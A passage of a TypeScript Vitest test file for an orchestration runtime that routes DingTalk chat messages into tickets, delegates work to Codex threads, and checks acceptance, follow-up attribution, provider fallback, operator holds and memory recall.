  expect(runtime.receiveDingTalk(dingTalkMessage('codex-confirm',{addressed:undefined,text:confirmation,replyToMessageId:initial.messageId,at:new Date().toISOString()}))).toBe('stored')
  await runtime.idle()
  expect(runtime.store.tickets.get(ticketId)).toMatchObject({ ended: { by: 'human', outcome: 'completed' },
    requesterCompletion: { triggerId: completionId, text: confirmation, evidenceGaps: expect.stringContaining('尚缺生产复测任务号') } })
  expect(await runTool(runtime.masterId, 'orchestrator_trigger_requeue', { trigger_id: completionId })).toMatchObject({ queued: false })
  expect((await api('GET', `tickets/${ticketId}`)).body).toMatchObject({
    requesterCompletion: { text: confirmation }, codex: { threadId, state: 'completed', turnId: 'turn-3' },
  })
  expect(existsSync(join(vault, 'short-term/当前事项.md'))).toBe(false)
  const writes = readFileSync(calls, 'utf8').trim().split('\n').map(line => JSON.parse(line))
  expect(writes.map(write => write.name)).toEqual(['start_codex_thread', 'send_to_codex_thread', 'send_to_codex_thread',
    'send_to_codex_thread'])
  expect(original.mock.calls.map(call => call[2])).toContain('turn-3')
  expect(writes[0].prompt).not.toContain('DSH_RESULT')
  expect(writes[1].prompt).toContain('继续核对另一个样本。')
  expect(writes[2].threadId).toBe(threadId)
  expect(writes[2].prompt).toContain('Authorized scope:')
  const followupPayload = JSON.parse(writes[2].prompt.split('\n\n').find((part: string) => part.startsWith('{"request"'))!)
  expect(followupPayload.inputs).toContainEqual(expect.objectContaining({
    requesterFollowup: true, evidence: expect.objectContaining({ text: '暂存本地改动，然后创建分支。' }),
  }))
  expect(writes[3].prompt).toContain('验收-42')

  original.mockResolvedValueOnce({ status: 'completed', items: [
    { type: 'CommandExecution', id: 'verified-test', command: 'pnpm test', status: 'completed',
      exit_code: 0, aggregated_output: '2 tests passed' },
  ] })
  const explicitTest = dingTalkMessage('auto-accept-test', { text: '运行 `pnpm test`' })
  expect(runtime.receiveDingTalk(explicitTest)).toBe('stored')
  await runtime.idle()
  const automated = await route({ kind: 'accept', trigger_id: key('dingtalk', explicitTest.conversationId, explicitTest.messageId),
    codex_workspace: workspace, title: '运行测试', acknowledgement: '运行项目测试并查看结果。' })
  const automatedId = (automated.ticket as { ticket_id: string }).ticket_id
  await runtime.effects.idle('codex-acceptance')
  expect(runtime.store.tickets.get(automatedId)).toMatchObject({ ended: { by: 'executor', outcome: 'completed' },
    assignments: [{ report: { state: 'ready', summary: expect.stringContaining('自动验收通过') } }] })

  const review = vi.spyOn(ReviewAgent.prototype, 'reviewAcceptance').mockImplementationOnce(async (_model, input) => ({
    outcome: 'pass', reason: '原任务数量已由只读查询复核。',
    checks: [{ requestId: input.requests[0]!.id, requirement: '检查任务共有 20 条', evidenceId: 'native-query',
      quote: 'Task 42 contains 20 entries' }],
  }))
  original.mockResolvedValueOnce({ status: 'completed', items: [
    { type: 'McpToolCall', id: 'native-query', tool: 'read_task', readOnlyHint: true, status: 'completed',
      result: { content: [{ type: 'text', text: 'Task 42 contains 20 entries' }] } },
  ] })
  const evidenceReview = dingTalkMessage('auto-accept-evidence', { text: '检查任务共有 20 条' })
  expect(runtime.receiveDingTalk(evidenceReview)).toBe('stored')
  await runtime.idle()
  const result = await route({ kind: 'accept', trigger_id: key('dingtalk', evidenceReview.conversationId, evidenceReview.messageId),
    codex_workspace: workspace, title: '核对任务数量', acknowledgement: '检查任务中是否有 20 条记录。',
    reviewed_ticket_ids: [automatedId], reason: '任务数量核对与运行测试是两项工作。' })
  const reviewId = (result.ticket as { ticket_id: string }).ticket_id
  await runtime.effects.idle('codex-acceptance')
  expect(review).toHaveBeenCalledTimes(1)
  expect(runtime.store.tickets.get(reviewId)).toMatchObject({ ended: { outcome: 'completed' },
    assignments: [{ report: { state: 'ready', summary: expect.stringContaining('Task 42 contains 20 entries') } }] })

  // The December 7 question quoted a file posted by another sender on a different message thread.
  const reportMessage = (messageId: string, at: string, text: string, overrides: Partial<DingTalkMessage> = {}) =>
    dingTalkMessage(messageId, { conversationId: 'report-replay', addressed: 'direct', at, text, ...overrides })
  const receive = async (message: DingTalkMessage) => {
    expect(runtime.receiveDingTalk(message)).toBe('stored')
    await runtime.idle()
    return key('dingtalk', message.conversationId, message.messageId)
  }
  const mockReportEvidence = (output: string) => {
    review.mockImplementationOnce(async (_model, input) => ({
      outcome: 'pass', reason: output,
      checks: input.requests.map(request => ({ requestId: request.id, requirement: request.text,
        evidenceId: 'report-query', quote: output })),
    }))
    original.mockResolvedValueOnce({ status: 'completed', items: [
      { type: 'CommandExecution', id: 'report-query', command: 'inspect-report', status: 'completed', exitCode: 0,
        aggregated_output: output },
    ] })
  }
  const acceptReport = (trigger_id: string, title: string) => route({
    kind: 'accept', trigger_id, title, acknowledgement: title, codex_workspace: workspace,
  })
  const reportOrigin = await receive(reportMessage('monthly-export', '2026-12-07T03:17:09.379Z', '可以分成 月份么？'))
  mockReportEvidence('已核对227个商户的10月和11月分月报表。')
  const monthly = await acceptReport(reportOrigin, '把商户充值消耗TOKEN成本数据按月拆分')
  const monthlyId = (monthly.ticket as { ticket_id: string }).ticket_id
  await runtime.effects.idle('codex-acceptance')
  const finished = runtime.store.tickets.get(monthlyId)!
  expect(finished.ended).toMatchObject({ by: 'executor', outcome: 'completed' })
  const file = reportMessage('report-file', '2026-12-07T03:27:49.693Z',
    '[文件] 商户充值消耗TOKEN与月度成本-2026年10-11月.xlsx', { senderId: 'report-file-sender' })
  await route({ kind: 'ignore', trigger_id: await receive(file), reason: '仅投递已产出的分月报表。' })
  const costsOrigin = await receive(reportMessage('cost-columns', '2026-12-07T03:28:18.000Z',
    '所以还有两列是全部渠道成本', { senderId: file.senderId }))
  const costs = await acceptReport(costsOrigin, '导出表增加两列全部渠道成本')
  const costsId = (costs.ticket as { ticket_id: string }).ticket_id
  await runtime.idle()
  runtime.engine.stopTicket(costsId)
  const refund = reportMessage('refund-question', '2026-12-07T03:46:21.518Z',
    '这个数据有考虑退款么？', { replyToMessageId: file.messageId })
  const refundId = await receive(refund)
  const refundThread = runtime.engine.candidate(refundId)!.thread.key
  expect(runtime.store.triggers.get(refundId)?.threads).not.toEqual(runtime.store.triggers.get(reportOrigin)?.threads)
  expect(await runTool(runtime.masterId, 'orchestrator_dingtalk_context', { trigger_id: refundId })).toMatchObject({
    completed_dingtalk_work: [{ ticket_id: monthlyId, state: 'completed', source_request: `trigger/${reportOrigin}` }],
  })
  await expect(acceptReport(refundId, '确认导出数据是否包含退款')).rejects.toThrow('completed work shown')
  const ticketCount = runtime.store.tickets.list().length
  const beforeReplay = readFileSync(calls, 'utf8')
  const attachRefund = (ticket_id: string, trigger_id = refundId) => route({
    kind: 'attach', trigger_id, ticket_id, note: '原发起人在同一单聊引用该分月报表，追问退款口径。',
  })
  const stoppedFollowup = await receive(reportMessage('stopped-followup', refund.at,
    '刚才全部渠道成本的两列还要继续确认。', { senderId: file.senderId }))
  expect(await runTool(runtime.masterId, 'orchestrator_dingtalk_context', { trigger_id: stoppedFollowup })).toMatchObject({
    completed_dingtalk_work: [],
  })
  await expect(attachRefund(costsId, stoppedFollowup)).rejects.toThrow('verified message thread')
  for (const overrides of [{ senderId: 'other-requester' }, { conversationId: 'other-conversation' }]) {
    const id = await receive(reportMessage(`refund-${Object.values(overrides)[0]}`, refund.at, refund.text, overrides))
    expect(runtime.engine.candidate(id)?.strength).toBe('explicit')
    await expect(attachRefund(monthlyId, id)).rejects.toThrow('verified message thread')
  }
  expect(runtime.store.tickets.get(costsId)?.ended).toMatchObject({ by: 'human', outcome: 'stopped' })
  expect(readFileSync(calls, 'utf8')).toBe(beforeReplay)
  mockReportEvidence('已复核10月和11月分月口径，导出SQL未扣减退款。')
  expect(await attachRefund(monthlyId)).toMatchObject({ ticket: { ticket_id: monthlyId } })
  await runtime.idle()
  await runtime.effects.idle('codex-acceptance')
  expect(runtime.receiveDingTalk(refund)).toBe('duplicate')
  expect(runtime.store.tickets.list()).toHaveLength(ticketCount)
  expect(runtime.store.threads.get(refundThread)?.subscriptions).toEqual([])
  expect(runtime.store.triggers.disposition(refundId)?.fanout).toEqual([monthlyId])
  expect(runtime.store.tickets.get(monthlyId)).toMatchObject({
    mandate: finished.mandate, ended: { by: 'executor', outcome: 'completed' },
    assignments: [finished.assignments[0], { report: { state: 'ready', summary: expect.stringContaining('自动验收通过') } }],
  })
  const replayWrites = readFileSync(calls, 'utf8').slice(beforeReplay.length).trim().split('\n').map(line => JSON.parse(line))
  expect(replayWrites).toEqual([{ name: 'send_to_codex_thread', threadId, prompt: expect.stringContaining(refund.text) }])
})

it('preserves matter ownership on restart without the legacy nightly writer', async () => {
  const workspace = await startDirect()
  const ticketId = await acceptDirect(workspace)
  const id = runtime.store.tickets.get(ticketId)!.matterId
  expect(id).toBeTruthy()
  await restart()
  await runtime.ready
  expect(runtime.store.tickets.get(ticketId)?.matterId).toBe(id)
  expect(runtime.effects.pending('matter-memory-review','current')).toBe(false)
})

it('shows the SQLite ticket note on the overview without an Obsidian vault', async () => {
  const workspace = await startDirect()
  const ticketId = await acceptDirect(workspace)
  expect((await api('GET', 'overview')).body).toMatchObject({
    ticketNotes: [{ id: ticketId, title: '测试环境排障', sources: [{ source: 'DingTalk', reference: 'original' }] }],
  })
  const legacy = new MatterMemory(runtime.store)
  expect(legacy.list().filter(item => item.ticketId === ticketId)).toHaveLength(1)
})

describe('DingTalk with direct Codex execution', () => {
  it('assesses an authenticated message once and rejects an in-flight result after a source conflict', async () => {
    const time=vi.spyOn(Date,'now').mockReturnValue(Date.now())
    await startDirect({ discoveryMode:'live',followMode:'live',dingTalkIsolatedRouting:true })
    const consumer=runtime['collection'].assessment!
    consumer.stop()
    await consumer.tick()
    const journal=new CollectionStore(runtime.store)
    const at=new Date(Date.now()).toISOString()
    const message=dingTalkMessage('formal-intake',{at,addressed:'direct',text:'请核对导出配置'})
    const record={id:key(message.conversationId,message.messageId),group:message.conversationId,kind:'message',at:Date.parse(at),
      text:message.text,detail:{message:message.messageId,sender:message.senderId,direct:true}}
    const account=key('test:direct','*')
    const review=vi.spyOn(ReviewAgent.prototype,'evaluateMessages').mockImplementation(async (_model,input)=>{
      const {inputs}=input as {inputs:{id:string;text:string}[]}
      return {fragments:inputs.map(row=>({input:row.id,start:0,end:row.text.length,outcome:'ignore',reason:'测试用通知',references:[]}))}
    })
    journal.put('dingtalk',account,record)
    expect(runtime['receiveCollectedDingTalk'](message)).toBe('stored')
    await consumer.tick()
    time.mockReturnValue(Date.now()+16000)
    await consumer.tick()
    expect((await consumer.view()).outcomes).toMatchObject({ignore:1})
    expect(review).toHaveBeenCalledTimes(1)
    expect(runtime['receiveCollectedDingTalk'](message)).toBe('stored')
    await consumer.tick()
    expect(review).toHaveBeenCalledTimes(1)
    const other={...message,messageId:'formal-conflict',text:'请检查测试环境'}
    const otherRecord={...record,id:key(other.conversationId,other.messageId),text:other.text,detail:{...record.detail,message:other.messageId}}
    journal.put('dingtalk',account,otherRecord)
    let finish!: ()=>void
    review.mockImplementationOnce(async (_model,input)=>{
      const {inputs}=input as {inputs:{id:string;text:string}[]}
      await new Promise<void>(resolve=>{finish=resolve})
      return {fragments:inputs.map(row=>({input:row.id,start:0,end:row.text.length,outcome:'new',target:'new',title:'不应写入事项',progress:'旧判断',reason:'旧判断',references:[]}))}
    })
    expect(runtime['receiveCollectedDingTalk'](other)).toBe('stored')
    time.mockReturnValue(Date.now()+16000)
    const pending=consumer.tick()
    await vi.waitFor(()=>expect(review).toHaveBeenCalledTimes(2))
    journal.put('dingtalk',account,{...otherRecord,partial:true,detail:{...otherRecord.detail,identityConflict:true}})
    finish()
    await pending
    expect(runtime.store.tickets.open()).toEqual([])
    expect(new MatterMemory(runtime.store).list()).toEqual([])
  })

  it('routes each admitted request in isolation and checks the workspace before accepting it', async () => {
    const workspace = await startDirect({ dingTalkIsolatedRouting: true })
    const model = { provider: 'test-provider', model: 'test-model', reasoningEffort: 'high' }
    vi.spyOn(agents.get(runtime.masterId)!.session, 'requestHeader').mockReturnValue({ config: { ...model, extraRequestField: true } })
    const review = vi.spyOn(ReviewAgent.prototype, 'reviewIntake')
      .mockResolvedValueOnce({ kind: 'ignore', reason: '仅告知维护时段。' })
      .mockResolvedValueOnce({ kind: 'find_workspace', search_terms: ['导出'] })
      .mockResolvedValueOnce({ kind: 'accept', title: '修复导出空白页', acknowledgement: '我会修复导出时出现的空白页。',
        codex_workspace: workspace, reason: '这是一个独立的导出缺陷。' })
    const notice = dingTalkMessage('isolated-notice', { text: '今晚八点维护，只是通知一下。' })
    const request = dingTalkMessage('isolated-change', { text: '帮我修一下报表导出时出现的空白页。' })
    expect(runtime.receiveDingTalk(notice)).toBe('stored')
    await runtime.idle()
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()

    expect(review).toHaveBeenCalledTimes(3)
    expect(review.mock.calls.map(([selected]) => selected)).toEqual([model, model, model])
    expect(review.mock.calls[1]![1]).toMatchObject({ workspaces: null, candidate: { text: request.text, strength: 'explicit', addressed: 'mention' } })
    expect(review.mock.calls[2]![1]).toMatchObject({ workspaces: [{ path: workspace }] })
    expect(review.mock.calls[1]![1]).not.toHaveProperty('previous_decisions')
    expect(deliveries.mock.calls.some(([delivery]) => delivery.text.startsWith('{"kind":"candidate"'))).toBe(false)
    expect(runtime.store.tickets.open().map(ticket => ticket.origin.triggerId)).toEqual([key('dingtalk', request.conversationId, request.messageId)])
  })

  it.each([
    ['TIMEOUT', '接单研判期间模型请求超时，会话结束时未提交结果'],
    ['RATE_LIMIT', 'DSH did not return a routing decision'],
  ])('records unavailable without exposing raw %s provider errors or starting work', async (code, reason) => {
    await startDirect({ dingTalkIsolatedRouting: true })
    deliveries.mockImplementation(({ sessionId }) => {
      if (!sessionId.includes('-intake-')) return
      const agent = agents.get(sessionId)!
      const session = agent.session as typeof agent.session & { append(type: string, data: unknown): void }
      queueMicrotask(() => {
        agent.inbox.nextTurn.length = 0
        session.append('turn/start', { turn: 1 })
        session.append('llm/retry', { failure: { code, message: 'private provider details' } })
        session.append('turn/end', { turn: 1, reason: { kind: 'error' } })
        agent.status = 'idle'
      })
    })
    const request = dingTalkMessage('isolated-model-timeout', { text: '请检查测试环境的导出功能。' })
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()
    const triggerId = key('dingtalk', request.conversationId, request.messageId)
    const decision = runtime.store.triggers.disposition(triggerId)?.decisionId
    expect(decision && runtime.store.decisions.get(decision)).toMatchObject({
      kind: 'unavailable', reason: [{ code: 'said', values: { text: reason } }],
    })
    expect(deliveries.mock.calls.filter(([delivery]) => delivery.sessionId.includes('-intake-'))).toHaveLength(1)
    expect(runtime.store.tickets.open()).toEqual([])
    expect(new MatterMemory(runtime.store).list()).toEqual([])
  })

  it.each(['success', 'timeout', 'rate-limit'])('uses the signed-in DSH account at most once on inferoute timeout (%s)', async outcome => {
    await startDirect({ dingTalkIsolatedRouting: true })
    writeFileSync(join(directory, 'review-account-fallback'), 'inferoute-timeout')
    vi.spyOn(agents.get(runtime.masterId)!.session, 'requestHeader').mockReturnValue({ config: { provider: 'inferoute', model: 'deepseek-v4-pro' } })
    const ids: string[] = []
    const selected: unknown[] = []
    deliveries.mockImplementation(({ sessionId }) => {
      if (!sessionId.includes('-intake-')) return
      ids.push(sessionId)
      const agent = agents.get(sessionId)!
      const session = agent.session as typeof agent.session & { append(type: string, data: unknown): void; snapshotEvents(): { type: string; data: unknown }[] }
      selected.push(session.snapshotEvents().find(e => e.type === 'model/selection')?.data)
      queueMicrotask(() => {
        agent.inbox.nextTurn.length = 0
        session.append('turn/start', { turn: 1 })
        const submissions = [...runtime['reviewAgent']['submissions']]
        if (ids.length === 2 && outcome === 'success') {
          expect(submissions.map(([id]) => id)).toEqual([sessionId])
          submissions[0]![1]({ decision: { kind: 'ignore', reason: '仅同步进展' } })
        } else {
          session.append('llm/retry', { provider: ids.length === 1 ? 'inferoute' : 'deepseek-account',
            failure: { code: outcome === 'rate-limit' ? 'RATE_LIMIT' : 'TIMEOUT' } })
        }
        session.append('turn/end', { turn: 1, reason: { kind: 'aborted' } })
        agent.status = 'idle'
      })
    })
    const request = dingTalkMessage('fallback-'+outcome, { text: '同步测试进展。' })
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()
    expect(selected).toEqual([{ provider: 'inferoute', model: 'deepseek-v4-pro' },
      ...(outcome === 'rate-limit' ? [] : [{ provider: 'deepseek-account', model: 'deepseek-flash' }])])
    expect(new Set(ids).size).toBe(ids.length)
    const id = runtime.store.triggers.disposition(key('dingtalk', request.conversationId, request.messageId))?.decisionId
    expect(id && runtime.store.decisions.get(id)?.kind).toBe(outcome === 'success' ? 'ignore' : 'unavailable')
    expect(runtime.store.tickets.open()).toEqual([])
    expect(runtime['reviewAgent']['submissions'].size).toBe(0)
  })

  it('records a missing workspace without accepting an unverified model selection', async () => {
    await startDirect({ dingTalkIsolatedRouting: true })
    vi.spyOn(ReviewAgent.prototype, 'reviewIntake')
      .mockResolvedValueOnce({ kind: 'find_workspace', search_terms: ['发票'] })
      .mockResolvedValueOnce({ kind: 'accept', title: '核查发票状态', acknowledgement: '我会查询发票状态。',
        codex_workspace: '/unregistered', reason: '这是新的查询。' })
    const request = dingTalkMessage('isolated-missing-project', { text: '查一下 I1234 发票为什么没提交。' })
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()
    const triggerId = key('dingtalk', request.conversationId, request.messageId)
    const decision = runtime.store.triggers.disposition(triggerId)?.decisionId
    expect(decision && runtime.store.decisions.get(decision)).toMatchObject({ kind: 'unavailable', audit: { manual: true } })
    expect(runtime.store.tickets.open()).toEqual([])
  })

  it('keeps an isolated matter route that left out its current state, using the message itself', async () => {
    await startDirect({ dingTalkIsolatedRouting: true })
    vi.spyOn(ReviewAgent.prototype, 'reviewIntake').mockResolvedValueOnce({ kind: 'matter', title: '中转站接入流水线', reason: '对齐中' })
    const request = dingTalkMessage('isolated-matter', { addressed: 'direct', text: '放开了，你再试试' })
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()
    const triggerId = key('dingtalk', request.conversationId, request.messageId)
    const decision = runtime.store.triggers.disposition(triggerId)?.decisionId
    expect(decision && runtime.store.decisions.get(decision)).toMatchObject({ kind: 'ignore', audit: { matter: expect.any(String) } })
    expect(new MatterMemory(runtime.store).list()).toEqual([expect.objectContaining({ title: '中转站接入流水线', progress: '放开了，你再试试' })])
  })

  it('offers a quoted self-chat matter for explicit Codex handoff and starts that matter in the verified workspace', async () => {
    const workspace = await startDirect({ dingTalkIsolatedRouting: true })
    const self = { addressed: 'direct' as const, conversationId: 'self-chat', senderId: 'operator-me' }
    const startedAt = Date.now() - 180_000
    runtime.store.set(sentNotice('self-notice'), { ticketId: '', conversationId: self.conversationId })
    const review = vi.spyOn(ReviewAgent.prototype, 'reviewIntake')
      .mockResolvedValueOnce({ kind: 'matter', title: '调整 DSH 模型配置', memory_progress: '配置参数已整理，等接手' })
      .mockResolvedValueOnce({ kind: 'existing' })
    const first = dingTalkMessage('self-config', { ...self, at: new Date(startedAt).toISOString(), text: '我把 DSH 模型配置参数整理好了。' })
    expect(runtime.receiveDingTalk(first)).toBe('stored')
    await runtime.idle()
    const memory = new MatterMemory(runtime.store)
    const matter = memory.list()[0]!
    const status = dingTalkMessage('self-config-status', { ...self, replyToMessageId: first.messageId,
      at: new Date(startedAt + 60_000).toISOString(), text: '这个配置到哪一步了？' })
    expect(runtime.receiveDingTalk(status)).toBe('stored')
    await runtime.idle()
    expect(runtime.store.tickets.open()).toEqual([])
    expect(memory.list().find(item => item.id === matter.id)?.ticketId).toBeUndefined()

    review.mockResolvedValueOnce({ kind: 'find_workspace', search_terms: ['DSH', '模型配置'] })
      .mockResolvedValueOnce({ kind: 'accept', title: '调整 DSH 模型配置', acknowledgement: '我交给 Codex 调整这份配置。',
        codex_workspace: workspace, matter_id: matter.id })
    const request = dingTalkMessage('self-config-start', { ...self, replyToMessageId: first.messageId,
      at: new Date(startedAt + 120_000).toISOString(), text: '把这个配置处理一下，让 Codex 做。' })
    expect(runtime.receiveDingTalk(request)).toBe('stored')
    await runtime.idle()

    expect(review.mock.calls[2]?.[1]).toMatchObject({ workspaces: null, candidate: {
      operator_self_chat: true, text: request.text, attribution: { belongs_to: { kind: 'matter', work_id: matter.id, via: 'quote' } },
    } })
    expect(review.mock.calls[3]?.[1]).toMatchObject({ workspaces: [{ path: workspace }] })
    const triggerId = key('dingtalk', request.conversationId, request.messageId)
    const tickets = runtime.store.tickets.open()
    expect(tickets.map(ticket => ticket.origin.triggerId)).toEqual([triggerId])
    expect(memory.read([], matter.id).items[0]?.ticketId).toBe(tickets[0]!.id)
  })

  it('holds a step for the operator’s own Codex chat from a bare 「等等」 or on Mate', async () => {
    await startDirect()
    expect(runtime.receiveDingTalk(dingTalkMessage('self-chat-hold', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me' })))
      .toBe('stored')
    runtime.store.set(sentNotice('chat-notice'), { ticketId: '', conversationId: 'self-chat', workId: 'm' })
    const announce = (id: string) => runtime.store.set(workStep('m'), { id, workId: 'm', kind: 'matter', title: '中转站接入流水线',
      chat: { threadId: 't', workspace: '/w', title: '中转站', owner: 'operator' }, step: '重试主机部署', reason: '',
      evidence: [], proposedAt: new Date().toISOString(), dueAt: new Date(Date.now() + 120_000).toISOString(), state: 'announced' })
    announce('chat-a')
    expect(runtime.receiveDingTalk(dingTalkMessage('chat-hold-quote', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      replyToMessageId: 'chat-notice', text: '等等' }))).toBe('stored')
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-a', state: 'held', why: 'DingTalk' })
    announce('chat-b')
    expect(runtime.receiveDingTalk(dingTalkMessage('chat-hold-bare', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      text: '等一下' }))).toBe('stored')
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-b', state: 'held' })
    announce('chat-c')
    expect(await api('POST', 'mate/steps/hold', { workId: 'm', stepId: 'chat-x' })).toMatchObject({ status: 400 })
    expect(await api('POST', 'mate/steps/hold', { workId: 'm', stepId: 'chat-c' })).toMatchObject({ status: 200 })
    expect(runtime.store.get(workStep('m'))).toMatchObject({ id: 'chat-c', state: 'held', why: 'Mate' })
  })

  it('delivers same-conversation context with a one-line DingTalk follow-up before routing', async () => {
    await startDirect()
    const finding = dingTalkMessage('voiceover-finding', { addressed: undefined, at: '2026-12-09T02:30:43.329Z',
      text: '预发已定位：手动口播的 speechId 格式错误，同时还缺少候选同步。' })
    const followup = dingTalkMessage('voiceover-followup', { at: '2026-12-09T02:31:08.777Z',
      text: '@王工 手动先写口播后执行换一条分析' })
    const otherRoom = { ...finding, messageId: 'other-room-finding', conversationId: 'other-chat' }
    const later = { ...finding, messageId: 'later-finding', at: '2026-12-09T02:31:30.000Z' }
    for (const message of [finding, otherRoom, later, followup]) expect(runtime.receiveDingTalk(message)).toBe('stored')
    await runtime.idle()

    const triggerId = key('dingtalk', followup.conversationId, followup.messageId)
    const priorId = key('dingtalk', finding.conversationId, finding.messageId)
    expect(runtime.store.triggers.get(priorId)?.threads).not.toEqual(runtime.store.triggers.get(triggerId)?.threads)
    const cards = deliveries.mock.calls.flatMap(([delivery]) => delivery.text.startsWith('{"kind":"candidate"')
      ? [JSON.parse(delivery.text)] : [])
    const card = cards.find(candidate => candidate.trigger_id === triggerId)
    expect(card).toMatchObject({ text: followup.text, addressed: 'mention', dingtalk_context: {
      preceding_messages: [{ message_id: finding.messageId, text: finding.text }], preceding_messages_unavailable: false,
    } })
    expect(card.dingtalk_context.preceding_messages).toHaveLength(1)
  })

  it('uses a dedicated Obsidian vault for verified long-term recall', async () => {
    const vault = join(directory, 'memory-vault')
    for (const name of ['.obsidian', 'short-term', 'long-term/entries']) mkdirSync(join(vault, name), { recursive: true })
    writeFileSync(join(vault, '.superagent-memory-v1'), 'SuperAgent Memory v1\n')
    const workspace = await startDirect({ memoryVaultPath: vault })
    const ticketId = await acceptDirect(workspace)
    const lesson = { stages: ['verification'], trigger: '恢复与修复', conditions: ['同时要求两个结果'],
      action: '分别收集恢复与修复的证据', verify: '两份证据均匹配当前输入' }
    const remember = () => runTool(runtime.masterId, 'orchestrator_memory_remember', { ticket_id: ticketId, lesson })
    await expect(remember()).rejects.toThrow('completed ticket')

    runtime.engine.report(ticketId, { state: 'ready', summary: '已定位具体缺项，见工单记录 evidence-01' })
    runtime.engine.acceptReview(ticketId, Date.parse(runtime.store.tickets.get(ticketId)!.updatedAt))
    await runtime.idle()
    expect(runtime.store.tickets.get(ticketId)?.ended?.outcome).toBe('completed')

    expect(await remember()).toMatchObject({ created: true })
    expect(await remember()).toMatchObject({ created: false })
    expect(readdirSync(join(vault, 'long-term/entries'))).toHaveLength(1)
    expect(await runTool(runtime.masterId, 'orchestrator_memory_recall', { stage: 'verification', query: '恢复与修复' }))
      .toMatchObject({ entries: [{ action: lesson.action, evidence: `ticket/${ticketId}` }] })
    expect(await runTool(runtime.masterId, 'orchestrator_memory_recall', { stage: 'routing', query: '恢复与修复' }))
      .toEqual({ entries: [] })

    const projectDir = join(vault, 'long-term/projects')
    mkdirSync(projectDir)
    for (const [id, summary, alias] of [
      ['storemate-merchant', '商户端', '旺宝商户端'],
      ['storemate-merchant-entry-h5', '商户进件', '商户进件'],
    ]) {
      writeFileSync(join(projectDir, `${id}.md`), [
        '---', `id: ${id}`, `workspace: /coding/${id}`, `summary: ${summary}`,
        `keywords: [${alias}]`, 'sources: [README.md]', '---', '', `# ${summary}`,
      ].join('\n'))
    }
    const search = (stage: string, query: string) => runTool(runtime.masterId, 'orchestrator_memory_recall', { stage, query })
    expect(await search('routing', '请定位 storemate-merchant-entry-h5')).toMatchObject({
      projects: [{ id: 'storemate-merchant-entry-h5', workspace: '/coding/storemate-merchant-entry-h5' }],
    })
    expect(await search('delegation', '商户进件 H5')).toMatchObject({ projects: [{ id: 'storemate-merchant-entry-h5' }] })
    expect(await search('verification', '商户进件 H5')).toEqual({ entries: [] })
  })

  it.each([
    { paused: false, enabled: true, starts: true },
    { paused: true, enabled: true, starts: false },
    { paused: false, enabled: false, starts: false },
  ])('starts the managed listener on startup with paused=$paused and source enabled=$enabled', async ({ paused, enabled, starts }) => {
    const start = vi.spyOn(DingTalkListener.prototype, 'start').mockReturnValue({ state: 'starting' })
    const settings = runtime.store.settings()
    runtime.store.saveSettings({ ...settings, paused, sources: { ...settings.sources, dingtalk: { enabled, config: {} } } })
    await startDirect()
    expect(start).toHaveBeenCalledTimes(starts ? 1 : 0)
  })

  it('records a Codex turn that waits on someone else as waiting, without acceptance', async () => {
    const final = '已定位导出缺退款列，需要李想提供导出样本才能验证。\nDSH_WAITING {"for":"李想","what":"导出样本"}'
    const workspace = await startDirect({}, final)
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const ticket = runtime.store.tickets.get(ticketId)!
    expect(ticketStage(ticket)).toEqual({ stage: 'idle' })
    expect(ticket.assignments.at(-1)?.report).toMatchObject({ state: 'waiting', summary: '已定位导出缺退款列，需要李想提供导出样本才能验证。' })
    expect(runtime.store.get(ticketWaiting(ticketId))).toMatchObject({ for: '李想', what: '导出样本', since: ticket.assignments.at(-1)?.report?.at })
    expect(runtime.effects.pending('codex-acceptance')).toBe(false)
    const prompts = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8')
    expect(prompts).toContain('DSH_WAITING')
    expect((await api('GET', 'mate/snapshot')).body).toMatchObject({ tickets: [{ id: ticketId, stage: 'idle',
      waiting: { for: '李想', what: '导出样本', overdue: false, newMessages: 0 } }] })
    const later = await api('POST', `mate/tickets/${ticketId}/wait-longer`, { updatedAtMs: Date.parse(ticket.updatedAt) })
    expect(later.status).toBe(200)
    expect((await api('POST', `mate/tickets/${ticketId}/wait-longer`, { updatedAtMs: 1 })).status).toBe(400)
  })

  it('holds a note for the Codex chat while the operator works in it there, without sending it', async () => {
    const workspace = await startDirect({}, '已核对测试日志。')
    const ticketId = await acceptDirect(workspace)
    await runtime.idle()
    const turns = vi.spyOn(codexThreadLog, 'localCodexThreadTurns').mockResolvedValue([
      { id: 'operator-turn', by: 'operator', startedAt: Date.now(), status: 'running', text: '再看一下日志', items: [] }])
    const before = readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8').trim().split('\n').length
    runtime.engine.note(ticketId, '同事补充：测试环境 MQ 地址已改回公网。')
    await runtime.idle()
    expect(turns).toHaveBeenCalled()
    expect(readFileSync(join(directory, 'codex-direct-calls.jsonl'), 'utf8').trim().split('\n')).toHaveLength(before)
    expect(runtime.store.tickets.get(ticketId)?.undelivered).toHaveLength(1)
    expect(runtime.effects.pending('codex-executor', ticketId)).toBe(true)
  })

  it.each([true,false])('consumes collected native turns through a durable live subscription with tool output=%s',async(verified)=>{
    const home=join(directory,'codex-home'), root=join(realpathSync(directory),'coding')
    mkdirSync(join(home,'sessions'),{recursive:true})
    vi.stubEnv('CODEX_HOME',home)
    const db=new DatabaseSync(join(home,'state_5.sqlite'))
    db.exec("CREATE TABLE threads(id TEXT PRIMARY KEY,cwd TEXT,rollout_path TEXT,title TEXT,updated_at INTEGER,archived INTEGER,source TEXT)")
    const file=join(home,'sessions',`rollout-${DIRECT_THREAD}.jsonl`)
    writeFileSync(join(home,'auth.json'),JSON.stringify({auth_mode:'chatgpt',tokens:{
      account_id:'synthetic',id_token:`fake.${Buffer.from(JSON.stringify({sub:'fixture-operator'})).toString('base64url')}.fake`}}))
    try {
      const workspace=await startDirect({codexConsumptionMode:'live',codexProjectPaths:[root]},'待补充。\nDSH_QUESTION {"question":"测试编号？"}')
